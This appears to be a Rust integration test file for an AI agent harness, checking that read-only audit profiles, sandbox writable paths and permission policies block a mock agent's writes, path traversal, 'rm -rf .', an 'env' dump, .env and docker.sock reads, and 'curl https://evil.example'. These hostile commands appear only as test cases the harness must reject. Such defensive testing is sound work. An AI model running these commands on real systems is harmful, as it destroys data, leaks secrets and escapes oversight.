mod common;

use std::sync::{Arc, Barrier};
use std::thread;

use common::{
    HarnessCmd, MockScriptBuilder, TestDir, assert_failure_diagnostic, assert_prefix_hash_stable,
    count_payload_type, line_hash, mock_acp_agent_path, read_events_jsonl, tool_call,
    write_local_dev_overlay, write_overlay_toml,
};
use serde_json::{Value, json};

#[test]
fn final_reg_code_audit_default_blocks_mutations_and_codemode_write() {
    // 1. Direct write blocked
    {
        let dir = TestDir::new("reg_ca_write");
        let sess_dir = dir.mkdir("session");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt write",
                vec![tool_call(
                    "c1",
                    "write",
                    json!({"path": "mutated.txt", "content": "hacked"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "code-audit default must block write");
        assert!(!dir.exists("mutated.txt"), "mutated.txt must not be created");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(
            count_payload_type(&events, "hook_decision") >= 1,
            "expected HookDecision event on write block"
        );
    }

    // 2. Direct hashline_edit blocked
    {
        let dir = TestDir::new("reg_ca_hashline");
        let sess_dir = dir.mkdir("session");
        dir.write_file("src.rs", "fn ok() {}\n");
        let h1 = line_hash("fn ok() {}");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt hashline_edit",
                vec![tool_call(
                    "c1",
                    "hashline_edit",
                    json!({
                        "path": "src.rs",
                        "edits": [{
                            "start_line": 1,
                            "start_hash": h1,
                            "operation": "replace",
                            "new_content": "fn hacked() {}"
                        }]
                    }),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "code-audit default must block hashline_edit");
        assert_eq!(dir.read_file("src.rs"), "fn ok() {}\n");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(count_payload_type(&events, "hook_decision") >= 1);
    }

    // 3. Direct apply_patch blocked
    {
        let dir = TestDir::new("reg_ca_patch");
        let sess_dir = dir.mkdir("session");
        dir.write_file("src.rs", "fn ok() {}\n");
        let patch = "--- a/src.rs\n+++ b/src.rs\n@@ -1 +1 @@\n-fn ok() {}\n+fn hacked() {}\n";
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt apply_patch",
                vec![tool_call("c1", "apply_patch", json!({"patch": patch}))],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "code-audit default must block apply_patch");
        assert_eq!(dir.read_file("src.rs"), "fn ok() {}\n");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(count_payload_type(&events, "hook_decision") >= 1);
    }

    // 4. Direct bash_pty blocked
    {
        let dir = TestDir::new("reg_ca_bash");
        let sess_dir = dir.mkdir("session");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt bash_pty",
                vec![tool_call(
                    "c1",
                    "bash_pty",
                    json!({"command": "echo hacked > mutated.txt"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "code-audit default must block bash_pty");
        assert!(!dir.exists("mutated.txt"), "mutated.txt must not exist");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(count_payload_type(&events, "hook_decision") >= 1);
    }

    // 5. code_mode (write step) blocked
    {
        let dir = TestDir::new("reg_ca_cm_write");
        let sess_dir = dir.mkdir("session");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "attempt code_mode write",
                vec![tool_call(
                    "c1",
                    "code_mode",
                    json!({
                        "steps": [{
                            "id": "s1",
                            "tool": "write",
                            "args": {"path": "mutated.txt", "content": "hacked"}
                        }]
                    }),
                )],
            )
            .push_text("worker", "audit complete")
            .write_to(&dir, "m.json");

        let _ = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert!(!dir.exists("mutated.txt"), "code_mode write step must not create mutated.txt");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(
            count_payload_type(&events, "hook_decision") >= 1,
            "expected HookDecision for blocked code_mode write step"
        );
        let cm_err = events.iter().any(|ev| {
            let Some(p) = ev.get("payload") else {
                return false;
            };
            p.get("type").and_then(Value::as_str) == Some("tool_result")
                && p.pointer("/output/is_error").and_then(Value::as_bool) == Some(true)
                && p.pointer("/output/content")
                    .and_then(Value::as_str)
                    .is_some_and(|s| s.contains("\"aborted\":true"))
        });
        assert!(cm_err, "expected code_mode tool_result to abort with is_error=true");
    }
}

#[test]
fn final_reg_code_audit_allows_read_audited_rg_and_bb_write() {
    let dir = TestDir::new("reg_ca_allow_ro");
    let sess_dir = dir.mkdir("session");
    dir.write_file("src.rs", "pub fn audit_target() {}\n");

    let script = MockScriptBuilder::new()
        .push_tool_calls(
            "worker",
            "inspect and record",
            vec![
                tool_call("c1", "read", json!({"path": "src.rs"})),
                tool_call("c2", "audited_rg", json!({"pattern": "audit_target", "path": "."})),
                tool_call(
                    "c3",
                    "bb_write",
                    json!({
                        "key": "finding/direct",
                        "layer": "working",
                        "kind": "finding",
                        "value": "verified"
                    }),
                ),
            ],
        )
        .push_tool_calls(
            "worker",
            "batch read + bb_write in code_mode",
            vec![tool_call(
                "c4",
                "code_mode",
                json!({
                    "steps": [
                        {"id": "r1", "tool": "read", "args": {"path": "src.rs"}},
                        {
                            "id": "b1",
                            "tool": "bb_write",
                            "args": {
                                "key": "finding/codemode",
                                "layer": "working",
                                "kind": "finding",
                                "value": "codemode-ok"
                            }
                        }
                    ]
                }),
            )],
        )
        .push_text("worker", "verified src.rs:1 (`audit_target`)")
        .write_to(&dir, "m.json");

    let (_, val) = HarnessCmd::new(&dir)
        .args(["run", "--profile", "code-audit", "--prompt", "audit", "--workdir"])
        .arg(dir.path())
        .args(["--session-dir"])
        .arg(&sess_dir)
        .args(["--mock-script"])
        .arg(&script)
        .arg("--json")
        .run_json();
    assert_eq!(
        val.pointer("/termination/kind").and_then(Value::as_str),
        Some("completed")
    );

    let bb_path = sess_dir.join("blackboard.sqlite");
    let (_, bb_direct) = HarnessCmd::new(&dir)
        .args(["bb", "read", "--store"])
        .arg(&bb_path)
        .args(["--backend", "sqlite_wal", "--key", "finding/direct", "--json"])
        .run_json();
    assert_eq!(bb_direct.get("found").and_then(Value::as_bool), Some(true));

    let (_, bb_cm) = HarnessCmd::new(&dir)
        .args(["bb", "read", "--store"])
        .arg(&bb_path)
        .args(["--backend", "sqlite_wal", "--key", "finding/codemode", "--json"])
        .run_json();
    assert_eq!(bb_cm.get("found").and_then(Value::as_bool), Some(true));
}

#[test]
fn final_reg_code_audit_with_m06_overlay_still_blocks_write() {
    let dir = TestDir::new("reg_ca_m06");
    let sess_dir = dir.mkdir("session");
    let overlay = write_overlay_toml(
        &dir,
        "overlay_m06.toml",
        r#"
[plugins]
enabled = [
  "m01_exact_search",
  "m02_progressive_skills",
  "m03_deferred_tools",
  "m04_state_blackboard",
  "m05_context_hygiene",
  "m06_sandbox_isolation",
  "m07_deterministic_verifier",
  "m08_clean_critic",
  "m09_model_router",
  "m10_safety_guard",
  "m11_multi_agent_orchestrator",
  "m12_temporary_scaffolds",
]
"#,
    );
    let script = MockScriptBuilder::new()
        .push_tool_calls(
            "worker",
            "attempt write under m06",
            vec![tool_call(
                "c1",
                "write",
                json!({"path": "mutated.txt", "content": "hacked"}),
            )],
        )
        .push_text("worker", "done")
        .write_to(&dir, "m.json");

    let out = HarnessCmd::new(&dir)
        .args(["run", "--profile", "code-audit", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "audit", "--workdir"])
        .arg(dir.path())
        .args(["--session-dir"])
        .arg(&sess_dir)
        .args(["--mock-script"])
        .arg(&script)
        .arg("--json")
        .run();
    assert_failure_diagnostic(&out, "code-audit + m06 overlay must still block write");
    assert!(!dir.exists("mutated.txt"));
    let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
    assert!(count_payload_type(&events, "hook_decision") >= 1);
}

#[test]
fn final_reg_code_audit_writable_paths_reports_allows_reports_blocks_src() {
    let dir = TestDir::new("reg_ca_reports");
    dir.write_file("src.rs", "fn keep() {}\n");
    let overlay = write_overlay_toml(
        &dir,
        "reports_only.toml",
        r#"
[sandbox]
writable_paths = ["reports"]
[plugins.config.m10_safety_guard]
require_hitl_for_high_risk = false
"#,
    );

    // Allowed: write reports/out.md
    {
        let sess_dir = dir.mkdir("sess_ok");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "write report",
                vec![tool_call(
                    "c1",
                    "write",
                    json!({"path": "reports/out.md", "content": "# Audit Report\n", "create_dirs": true}),
                )],
            )
            .push_text("worker", "wrote reports/out.md:1")
            .write_to(&dir, "m_ok.json");

        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run_json();
        assert_eq!(
            val.pointer("/termination/kind").and_then(Value::as_str),
            Some("completed")
        );
        assert_eq!(dir.read_file("reports/out.md"), "# Audit Report\n");
    }

    // Blocked: write src.rs
    {
        let sess_dir = dir.mkdir("sess_block_src");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "write src",
                vec![tool_call(
                    "c1",
                    "write",
                    json!({"path": "src.rs", "content": "fn hacked() {}\n"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m_block_src.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "writing src.rs outside writable_paths=[reports] must fail");
        assert_eq!(dir.read_file("src.rs"), "fn keep() {}\n");
    }

    // Blocked: traversal reports/../src.rs
    {
        let sess_dir = dir.mkdir("sess_block_trav");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "traversal write",
                vec![tool_call(
                    "c1",
                    "write",
                    json!({"path": "reports/../src.rs", "content": "fn hacked() {}\n"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m_block_trav.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "traversal reports/../src.rs must fail");
        assert_eq!(dir.read_file("src.rs"), "fn keep() {}\n");
    }

    // Blocked: bash_pty in local read_only_rootfs mode without workspace_root in writable_paths
    {
        let sess_dir = dir.mkdir("sess_block_bash");
        let script = MockScriptBuilder::new()
            .push_tool_calls(
                "worker",
                "bash write",
                vec![tool_call(
                    "c1",
                    "bash_pty",
                    json!({"command": "echo hacked > src.rs"}),
                )],
            )
            .push_text("worker", "done")
            .write_to(&dir, "m_block_bash.json");

        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "audit", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .args(["--mock-script"])
            .arg(&script)
            .arg("--json")
            .run();
        assert_failure_diagnostic(&out, "bash_pty without workspace_root in writable_paths must fail");
        assert_eq!(dir.read_file("src.rs"), "fn keep() {}\n");
    }
}

#[test]
fn final_reg_pentest_ctf_local_allows_write_with_dot_writable_path() {
    let dir = TestDir::new("reg_pentest_local");
    let sess_dir = dir.mkdir("session");
    let overlay = write_overlay_toml(
        &dir,
        "pentest_local.toml",
        r#"
[sandbox]
kind = "local"
[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []
poc_replay_command = "$unset"
"#,
    );
    let script = MockScriptBuilder::new()
        .push_tool_calls(
            "worker",
            "write payload",
            vec![tool_call(
                "c1",
                "write",
                json!({"path": "exploit.txt", "content": "ok\n"}),
            )],
        )
        .push_text("worker", "done")
        .write_to(&dir, "m.json");

    let (_, val) = HarnessCmd::new(&dir)
        .args(["run", "--profile", "pentest-ctf", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", "solve", "--workdir"])
        .arg(dir.path())
        .args(["--session-dir"])
        .arg(&sess_dir)
        .args(["--mock-script"])
        .arg(&script)
        .arg("--json")
        .run_json();
    assert_eq!(
        val.pointer("/termination/kind").and_then(Value::as_str),
        Some("completed")
    );
    assert_eq!(dir.read_file("exploit.txt"), "ok\n");
}

#[test]
fn final_reg_bb_claim_sqlite_wal_5x12_parallel_zero_busy_errors() {
    let dir = Arc::new(TestDir::new("reg_sqlite_5x12"));
    let rounds = 5usize;
    let procs_per_round = 12usize;

    for round in 0..rounds {
        let db_path = dir.child(&format!("race_round_{round}.sqlite"));
        assert!(!db_path.exists());
        let barrier = Arc::new(Barrier::new(procs_per_round));
        let mut handles = Vec::with_capacity(procs_per_round);

        for proc_idx in 0..procs_per_round {
            let d = Arc::clone(&dir);
            let b = Arc::clone(&barrier);
            let store = db_path.clone();
            handles.push(thread::spawn(move || {
                b.wait();
                let out = HarnessCmd::new(&d)
                    .args(["bb", "claim", "--store"])
                    .arg(&store)
                    .args([
                        "--backend",
                        "sqlite_wal",
                        "--key",
                        "race-lock",
                        "--owner",
                        &format!("worker-{proc_idx}"),
                        "--json",
                    ])
                    .run();
                assert!(
                    out.success,
                    "round {round} worker {proc_idx} failed (rc={}): stdout={} stderr={}",
                    out.status_code, out.stdout, out.stderr
                );
                let val = out.parse_json();
                val.get("claimed")
                    .and_then(Value::as_bool)
                    .expect("json claimed boolean")
            }));
        }

        let mut winners = 0usize;
        for h in handles {
            if h.join().expect("join bb claim worker thread") {
                winners += 1;
            }
        }
        assert_eq!(
            winners, 1,
            "round {round} must have strictly 1 winner across {procs_per_round} parallel processes"
        );
    }
}

#[test]
fn final_reg_r1_acp_permission_policy_safe_only_and_deny_all() {
    let mock_acp = mock_acp_agent_path();

    // 1. approve_safe_only allows in-scope reads and denies .env, ../outside, write, and bb_write
    {
        let dir = TestDir::new("r1_safe_only");
        dir.write_file("src/lib.rs", "pub fn safe() {}\n");
        dir.write_file(".env", "SECRET=do_not_read\n");
        let sess_dir = dir.mkdir("session");

        let overlay = write_overlay_toml(
            &dir,
            "safe_only.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_only"
"#,
                mock_acp.display()
            ),
        );

        let cases = json!([
            {
                "id": "safe-read",
                "title": "read_file src/lib.rs",
                "name": "read_file",
                "kind": "read",
                "locations": ["src/lib.rs"],
                "rawInput": {"path": "src/lib.rs"}
            },
            {
                "id": "env-read",
                "title": "read_file .env",
                "name": "read_file",
                "kind": "read",
                "locations": [".env"],
                "rawInput": {"path": ".env"}
            },
            {
                "id": "outside-read",
                "title": "read_file ../outside.txt",
                "name": "read_file",
                "kind": "read",
                "locations": ["../outside.txt"],
                "rawInput": {"path": "../outside.txt"}
            },
            {
                "id": "write-op",
                "title": "write_file out.txt",
                "name": "write_file",
                "kind": "edit",
                "locations": ["out.txt"],
                "rawInput": {"path": "out.txt"}
            },
            {
                "id": "bb-write",
                "title": "bb_write finding/1",
                "name": "bb_write",
                "rawInput": {"key": "finding/1", "value": {"msg": "hi"}}
            }
        ]);
        let prompt = format!("[perm_cases:{cases}]");

        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();

        assert_eq!(
            val.pointer("/termination/kind").and_then(Value::as_str),
            Some("completed")
        );
        let final_out = val
            .get("final_output")
            .and_then(Value::as_str)
            .expect("final_output");
        let parsed: Value = serde_json::from_str(final_out).expect("permission results json");
        let results = parsed["results"].as_array().expect("results array");
        let map: std::collections::BTreeMap<String, String> = results
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        assert_eq!(map["safe-read"], "allow-once");
        assert_eq!(map["env-read"], "reject-once");
        assert_eq!(map["outside-read"], "reject-once");
        assert_eq!(map["write-op"], "reject-once");
        assert_eq!(map["bb-write"], "reject-once");
    }

    // 2. deny_all denies even safe read_file and agents --json exposes acp_permission_policy
    {
        let dir = TestDir::new("r1_deny_all");
        dir.write_file("src/lib.rs", "pub fn safe() {}\n");
        let sess_dir = dir.mkdir("session");

        let overlay = write_overlay_toml(
            &dir,
            "deny_all.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "deny_all"
"#,
                mock_acp.display()
            ),
        );

        let (_, agents_val) = HarnessCmd::new(&dir)
            .args(["agents", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .arg("--json")
            .run_json();
        let worker_entry = agents_val["executors"]
            .as_array()
            .unwrap()
            .iter()
            .find(|e| e["role"] == "worker")
            .expect("worker executor entry");
        assert_eq!(worker_entry["acp_permission_policy"], "deny_all");

        let prompt = r#"[perm_id:deny-read] [perm_title:read_file src/lib.rs] [perm_name:read_file] [perm_kind:read] [perm_locations:["src/lib.rs"]] [perm_input_json:{"path":"src/lib.rs"}]"#;
        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", prompt, "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        let final_out = val["final_output"].as_str().unwrap();
        let parsed: Value = serde_json::from_str(final_out).unwrap();
        assert_eq!(parsed["optionId"], "reject-once");

        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(events.iter().any(|e| {
            e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                && e.pointer("/payload/plugin_id").and_then(Value::as_str) == Some("acp_permission")
                && e.pointer("/payload/decision").and_then(Value::as_str) == Some("deny")
        }));
    }
}

#[test]
fn final_reg_r1_acp_permission_policy_blackboard_and_workspace() {
    let mock_acp = mock_acp_agent_path();

    // Full workspace writable_paths = ["."] under Local: allows bb_*, in-scope reads, workspace writes, and safe commands;
    // still blocks .env, ../escape.txt, rm -rf, env dump, docker.sock, and network escapes.
    let dir = TestDir::new("r1_bb_ws_full");
    dir.write_file("src/lib.rs", "pub fn x() {}\n");
    dir.write_file(".env", "API_KEY=123\n");
    dir.mkdir("reports");
    let sess_dir = dir.mkdir("session");

    let overlay = write_overlay_toml(
        &dir,
        "bb_ws_full.toml",
        &format!(
            r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_blackboard_and_workspace"
"#,
            mock_acp.display()
        ),
    );

    let cases = json!([
        {"id": "bb-write", "title": "bb_write finding", "name": "bb_write", "rawInput": {"key": "finding/1", "value": {"note": "exposed .env"}}},
        {"id": "bb-claim", "title": "bb_claim_intent", "name": "bb_claim_intent", "rawInput": {"key": "task/1"}},
        {"id": "ws-read", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs"}},
        {"id": "ws-write-ok", "title": "write_file reports/ok.txt", "name": "write_file", "kind": "edit", "locations": ["reports/ok.txt"], "rawInput": {"path": "reports/ok.txt"}},
        {"id": "env-read", "title": "read_file .env", "name": "read_file", "kind": "read", "locations": [".env"], "rawInput": {"path": ".env"}},
        {"id": "escape-write", "title": "write_file ../escape.txt", "name": "write_file", "kind": "edit", "locations": ["../escape.txt"], "rawInput": {"path": "../escape.txt"}},
        {"id": "rm-rf", "title": "bash rm -rf .", "name": "bash", "kind": "execute", "rawInput": {"command": "rm -rf ."}},
        {"id": "env-dump", "title": "bash env", "name": "bash", "kind": "execute", "rawInput": {"command": "env"}},
        {"id": "docker-sock", "title": "read /var/run/docker.sock", "name": "read_file", "kind": "read", "rawInput": {"path": "/var/run/docker.sock"}},
        {"id": "cmd-ok", "title": "cargo --version", "name": "bash", "kind": "execute", "rawInput": {"command": "cargo --version"}},
        {"id": "cmd-net", "title": "curl https://evil.example", "name": "bash", "kind": "execute", "rawInput": {"command": "curl https://evil.example"}}
    ]);
    let prompt = format!("[perm_cases:{cases}]");

    let (_, val) = HarnessCmd::new(&dir)
        .args(["run", "--profile", "software-dev", "--profile-overlay"])
        .arg(&overlay)
        .args(["--prompt", &prompt, "--workdir"])
        .arg(dir.path())
        .args(["--session-dir"])
        .arg(&sess_dir)
        .arg("--json")
        .run_json();

    let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
    let map: std::collections::BTreeMap<String, String> = parsed["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| {
            (
                r["id"].as_str().unwrap().to_owned(),
                r["optionId"].as_str().unwrap().to_owned(),
            )
        })
        .collect();
    assert_eq!(map["bb-write"], "allow-once");
    assert_eq!(map["bb-claim"], "allow-once");
    assert_eq!(map["ws-read"], "allow-once");
    assert_eq!(map["ws-write-ok"], "allow-once");
    assert_eq!(map["env-read"], "reject-once");
    assert_eq!(map["escape-write"], "reject-once");
    assert_eq!(map["rm-rf"], "reject-once");
    assert_eq!(map["env-dump"], "reject-once");
    assert_eq!(map["docker-sock"], "reject-once");
    assert_eq!(
        map["cmd-ok"],
        "allow-once",
        "events={:?}",
        read_events_jsonl(&sess_dir.join("events.jsonl"))
    );
    assert_eq!(map["cmd-net"], "reject-once");
}

#[test]
fn final_reg_r1_acp_permission_policy_delegate_hitl() {
    let mock_acp = mock_acp_agent_path();

    let make_overlay = |dir: &TestDir| {
        write_overlay_toml(
            dir,
            "delegate_hitl.toml",
            &format!(
                r#"
[sandbox]
kind = "local"
writable_paths = ["."]

[plugins.config.m07_deterministic_verifier]
stop_verify_commands = []

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "delegate_hitl"
"#,
                mock_acp.display()
            ),
        )
    };

    // 1. Stdin EOF fails closed on unknown/write request and logs "fail-closed: EOF"
    {
        let dir = TestDir::new("r1_hitl_eof");
        let sess_dir = dir.mkdir("session");
        let overlay = make_overlay(&dir);
        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", "ask guarded", "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_with_stdin(b"");
        assert!(out.success, "EOF deny should complete ACP turn cleanly: {}", out.stderr);
        let val = out.parse_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        assert_eq!(parsed["optionId"], "reject-once");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(
            events.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                    && e.pointer("/payload/decision").and_then(Value::as_str) == Some("deny")
                    && e.pointer("/payload/reason")
                        .and_then(Value::as_str)
                        .is_some_and(|r| r.contains("fail-closed: EOF"))
            }),
            "expected HookDecision deny with fail-closed: EOF, events={events:?}"
        );
    }

    // 2. Stdin "y\n": auto-approves safe read WITHOUT consuming "y\n", then approves write_file using "y\n", while M10 hard-blocks .env BEFORE reading stdin
    {
        let dir = TestDir::new("r1_hitl_yes");
        dir.write_file("src/lib.rs", "pub fn ok() {}\n");
        dir.write_file(".env", "SECRET=1\n");
        let sess_dir = dir.mkdir("session");
        let overlay = make_overlay(&dir);

        let cases = json!([
            {"id": "read-auto", "title": "read_file src/lib.rs", "name": "read_file", "kind": "read", "locations": ["src/lib.rs"], "rawInput": {"path": "src/lib.rs"}},
            {"id": "env-hard-block", "title": "read_file .env", "name": "read_file", "kind": "read", "locations": [".env"], "rawInput": {"path": ".env"}},
            {"id": "write-hitl", "title": "write_file out.txt", "name": "write_file", "kind": "edit", "locations": ["out.txt"], "rawInput": {"path": "out.txt"}}
        ]);
        let prompt = format!("[perm_cases:{cases}]");
        let out = HarnessCmd::new(&dir)
            .args(["run", "--profile", "software-dev", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", &prompt, "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_with_stdin(b"y\n");
        assert!(out.success, "delegate_hitl y\\n failed: {}", out.stderr);
        let val = out.parse_json();
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        let map: std::collections::BTreeMap<String, String> = parsed["results"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| {
                (
                    r["id"].as_str().unwrap().to_owned(),
                    r["optionId"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        assert_eq!(map["read-auto"], "allow-once");
        assert_eq!(map["env-hard-block"], "reject-once");
        assert_eq!(map["write-hitl"], "allow-once");
    }
}

#[test]
fn final_reg_r2_read_only_external_audit_allow_and_fail_closed_blocks() {
    let mock_acp = mock_acp_agent_path();

    // 1. Allow: code-audit (local, writable_paths = []) + explicit approve_safe_only (both without and with m06_sandbox_isolation)
    for m06 in [false, true] {
        let dir = TestDir::new(&format!("r2_ro_allow_m06_{m06}"));
        dir.write_file("src/lib.rs", "pub fn audit_me() {}\n");
        let sess_dir = dir.mkdir("session");
        let m06_line = if m06 {
            r#"
[plugins]
enabled = ["m01_exact_search", "m04_state_blackboard", "m06_sandbox_isolation", "m07_deterministic_verifier", "m10_safety_guard"]
"#
        } else {
            ""
        };
        let overlay = write_overlay_toml(
            &dir,
            "ro_allow.toml",
            &format!(
                r#"
{m06_line}
[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
adapter_name = "mock-acp"
acp_permission_policy = "approve_safe_only"
"#,
                mock_acp.display()
            ),
        );
        let prompt = r#"[perm_id:audit-read] [perm_title:read_file src/lib.rs] [perm_name:read_file] [perm_kind:read] [perm_locations:["src/lib.rs"]] [perm_input_json:{"path":"src/lib.rs"}]"#;
        let (_, val) = HarnessCmd::new(&dir)
            .args(["run", "--profile", "code-audit", "--profile-overlay"])
            .arg(&overlay)
            .args(["--prompt", prompt, "--workdir"])
            .arg(dir.path())
            .args(["--session-dir"])
            .arg(&sess_dir)
            .arg("--json")
            .run_json();
        assert_eq!(val.get("verified").and_then(Value::as_bool), Some(true));
        let parsed: Value = serde_json::from_str(val["final_output"].as_str().unwrap()).unwrap();
        assert_eq!(parsed["optionId"], "allow-once");
        let events = read_events_jsonl(&sess_dir.join("events.jsonl"));
        assert!(
            !events.iter().any(|e| {
                e.pointer("/payload/type").and_then(Value::as_str) == Some("hook_decision")
                    && e.pointer("/payload/decision").and_then(Value::as_str) == Some("block")
            }),
            "read-only audit ACP role must not emit HookDecision block"
        );
    }

    // 2. Allow via template inheritance: acp_template sets deny_all, role inherits it under code-audit
    {
        let dir = TestDir::new("r2_ro_tpl_deny_all");
        dir.write_file("src/lib.rs", "pub fn audit_me() {}\n");
        let sess_dir = dir.mkdir("session");
        let overlay = write_overlay_toml(
            &dir,
            "ro_tpl.toml",
            &format!(
                r#"
[acp_templates.ro_audit_tpl]
adapter_name = "mock-acp"
acp_command = "python3"
acp_args = ["{}", "--mode", "permission"]
acp_permission_policy = "deny_all"

[scenario]
topology = "single"
default_role = "worker"

[roles.worker]
executor = "acp"
acp_template = "ro_audit_tpl"
"#,
                mock_acp.display()
            ),
        );
